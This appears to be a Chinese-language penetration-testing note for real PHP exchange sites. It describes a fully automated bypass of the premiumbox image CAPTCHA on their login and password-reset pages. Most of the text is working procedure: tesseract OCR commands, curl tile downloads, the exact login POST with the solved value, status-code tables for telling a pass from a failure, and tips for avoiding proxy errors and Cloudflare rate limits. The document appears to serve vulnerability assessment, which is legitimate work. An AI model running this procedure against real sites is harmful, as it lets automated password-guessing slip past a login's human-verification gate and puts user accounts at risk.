# premiumbox captcha_sci「选出所有含目标数字的图」验证码：tesseract 全自动求解 + 服务端接受判据

（本组件在 bitkit.money 类 PHP 换汇所上同时出现在 **/login/**（登录）与 **/lostpass/**（找回口令）两个面；
 本条聚焦「人机验证闸门可被全自动通过」这一 auth-validate control 结论与可复用的求解/判读协议，
 邮箱存在性枚举的业务结论见另一条 bitkit lostpass 条目，不在此重复。）

## 1. 结论

- 验证码 6 张 tile 可**匿名批量下载**（无需登录），尺寸小、无噪点、单字符；
- `tesseract --psm 10 -c tessedit_char_whitelist=0123456789` 稳定判读，按 `data-id` 拼接提交即被服务端接受；
- 判据是 `status_code` 分叉：验证码没通过 `30`，通过后进入业务校验（登录侧 `1`）；
- 失败响应体**自带下一题**（`sk_answer` 新目标数字 + `sk_images` 6 个新 data-id），可同一响应内换题重解，
  单次尝试成本压到「1 次业务 POST + 若干取图」。

## 2. 前置条件

1. 目标为 premiumbox 系自研 PHP 站（页面里有 `class="captcha_sci_title"`、`class="sci_img"` + `data-id`）。
2. 本机 `tesseract`（实测 5.5.0）+ `--psm 10` 单字符模式、数字白名单。
3. **同一 CookieJar 全程复用**：`yid` 与会话强绑定，换会话会得到 `anticsfr` 类系统错误。
4. 直连（`--noproxy '*'` 或 python `ProxyHandler({})` / `requests(trust_env=False)`）；
   平台 mitm 代理对该类目标常恒 502。
5. 串行控速，约 40 发后 Cloudflare 会返 429 «Just a moment...»；只打自建账号/`example.com` 域邮箱，不做字典。

## 3. 流程

### 3.1 取页面：表单 action（含 yid）+ 题干 + 6 个 data-id

```http
GET /login/ HTTP/2
Host: <target>
User-Agent: <桌面 Chrome UA>
```

```html
<form method="post" class="ajax_post_form"
      action="https://<target>/premium_site_action-loginform.html?meth=post&yid=<YID>&ynd=0&lang=<L>">
  <input type="hidden" name="captcha_sci" value="" />
  <div class="captcha_sci_title">Выберите все картинки с изображением цифры "5"</div>
  <img src="https://<target>/wp-content/pn_uploads/captcha/2150028_WYE.png" class="sci_img" data-id="bwf" />
  ...（共 6 张）
</form>
```

**坑**：同一批 tile 常被页面里多个表单（登录/注册/找回）重复渲染 **4 次**，必须按 `data-id` **去重**再判读。

### 3.2 逐张下载 + OCR

```bash
curl -sS -k --noproxy '*' -b cj.txt -A "$UA" \
  "https://<target>/wp-content/pn_uploads/captcha/<num>_<data-id>.png" -o cap.png
tesseract cap.png stdout --psm 10 -c tessedit_char_whitelist=0123456789
```

输出示例（目标数字 5）：

```
tile dW8: ocr=''   target=5
tile 023: ocr='4'  target=5
tile im4: ocr='1'  target=5
tile bwf: ocr='5'  target=5      ← 选中
tile yvA: ocr='2'  target=5
tile x8U: ocr='5'  target=5      ← 选中
⇒ picks=['bwf','x8U'] ⇒ captcha_sci=bwfx8U
```

空识别（`ocr=''`）按「未命中」处理即可；不必追求 100%，错一次换题重来成本极低。

### 3.3 提交（决定性一步：看 status_code 分叉）

```http
POST /premium_site_action-loginform.html?meth=post&yid=<YID>&ynd=0&lang=<L> HTTP/2
Host: <target>
Content-Type: application/x-www-form-urlencoded
Referer: https://<target>/login/
X-Requested-With: XMLHttpRequest
Cookie: PHPSESSID=<同会话>

return_url=&logmail=probe<rand>%40example.com&pass=<错误口令>&user_pin=&captcha_sci=bwfx8U&submit=<urlencoded 登录>
```

```json
HTTP/2 200
{"status":"error","status_code":1,"status_text":"Ошибка! Неверная пара логин/пароль","errors":[],
 "sk_answer":"Выберите все картинки с изображением цифры <span>\"4\"</span> ...",
 "sk_images":["...6 张新图 HTML..."]}
```

→ `status_code=1` = **验证码被服务端接受**，已进入口令校验（人机闸门被绕过）。

阴性对照（同一 action，`captcha_sci=000000` 或已被消耗的旧值）：

```json
HTTP/2 200
{"status":"error","status_code":30,"status_text":"Ошибка! Вы не выбрали все изображения каптчи", ...}
```

## 4. status_code 判据表

| status_code | 回显 | 含义 |
|---|---|---|
| `30` | «Вы не выбрали все изображения каптчи» | 验证码未通过（空 / 只选了一部分 / 旧值） |
| `1`（登录面） | «Неверная пара логин/пароль» | **验证码已通过**，进入口令校验 ← 主判据 |
| `3`（找回面） | «Этот e-mail не зарегистрирован» | 验证码已通过，且邮箱未注册 |
| `1` + `anticsfr` | «Системная ошибка (код: anticsfr)» | `yid` 与会话不匹配，回 3.1 重取 |

**不要用 HTTP 状态码或响应长度判**：通过/未通过都是 200，只在 `status_code` 与 `status_text` 上分叉。

## 5. 必做的反向对照（否则不成立）

1. **阴性同源对照**：同一 action 提交 `captcha_sci=000000` → 必须得 `30`。
   若错值也得 `1`，说明验证码根本没参与校验（那是另一种缺陷，结论要改写为「服务端不校验验证码」）。
2. **换题重解**：用 `sk_answer` + `sk_images` 在**同一会话**内再解一轮，仍应得 `1`，证明非偶然。
3. **跨会话对照**：换 PHPSESSID 复用旧 `yid` → 应得 `anticsfr`，证明 yid 绑定会话。

## 6. 影响与诚实边界

- **成立**：登录面唯一的人机验证闸门可被**全自动**通过，使口令尝试只需 1 次 POST + 若干取图即可持续重试。
- **不声称**（本轮未测，避免高估）：
  - 未测账号锁定 / 失败次数限制 / 长时速率限制 ⇒ 不主张「可无限凭据强度验证」；
  - 未取得任何成功登录正样本 ⇒ 本条不涉及账号接管；
  - 错图提交次数过多仍会触发 CF 429。

## 7. 常见失败原因

1. 换会话不换 `yid` → `anticsfr`，看起来像「接口坏了」。
2. 每次请求都重抓页面导致 `yid` 与手里的 Cookie 错配。
3. 只选了一部分图 → `30`，被误读成存在性/成功信号。
4. tile 没按 `data-id` 去重，把 4 个表单的同一批图当成 24 张，拼接值永远错。
5. 走 mitm 代理 → 502 / TLS EOF，全阴性假结论。
6. 没有阴性对照就宣布「验证码被绕过」—— 这是最容易把误判当结论的地方。